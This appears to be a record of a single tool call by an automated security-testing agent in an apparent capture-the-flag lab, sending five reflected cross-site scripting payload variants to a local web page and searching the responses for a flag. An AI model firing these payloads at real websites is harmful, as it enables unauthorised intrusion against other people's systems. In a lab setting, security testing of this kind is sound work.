# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response body for flag string or payload rendering differences","directly_call_identifier":"xss_payload_variants_flag_search","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32806","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"flag","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=\u003csvg onload=alert('XSS')\u003e\n/page?name=\u003cimg src=x onerror=alert('XSS')\u003e\n/page?name=\u003cbody onload=alert('XSS')\u003e\n/page?name=\u003cinput onfocus=alert('XSS') autofocus\u003e\n/page?name=\u003cmarquee onstart=alert('XSS')\u003e\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10}}
```

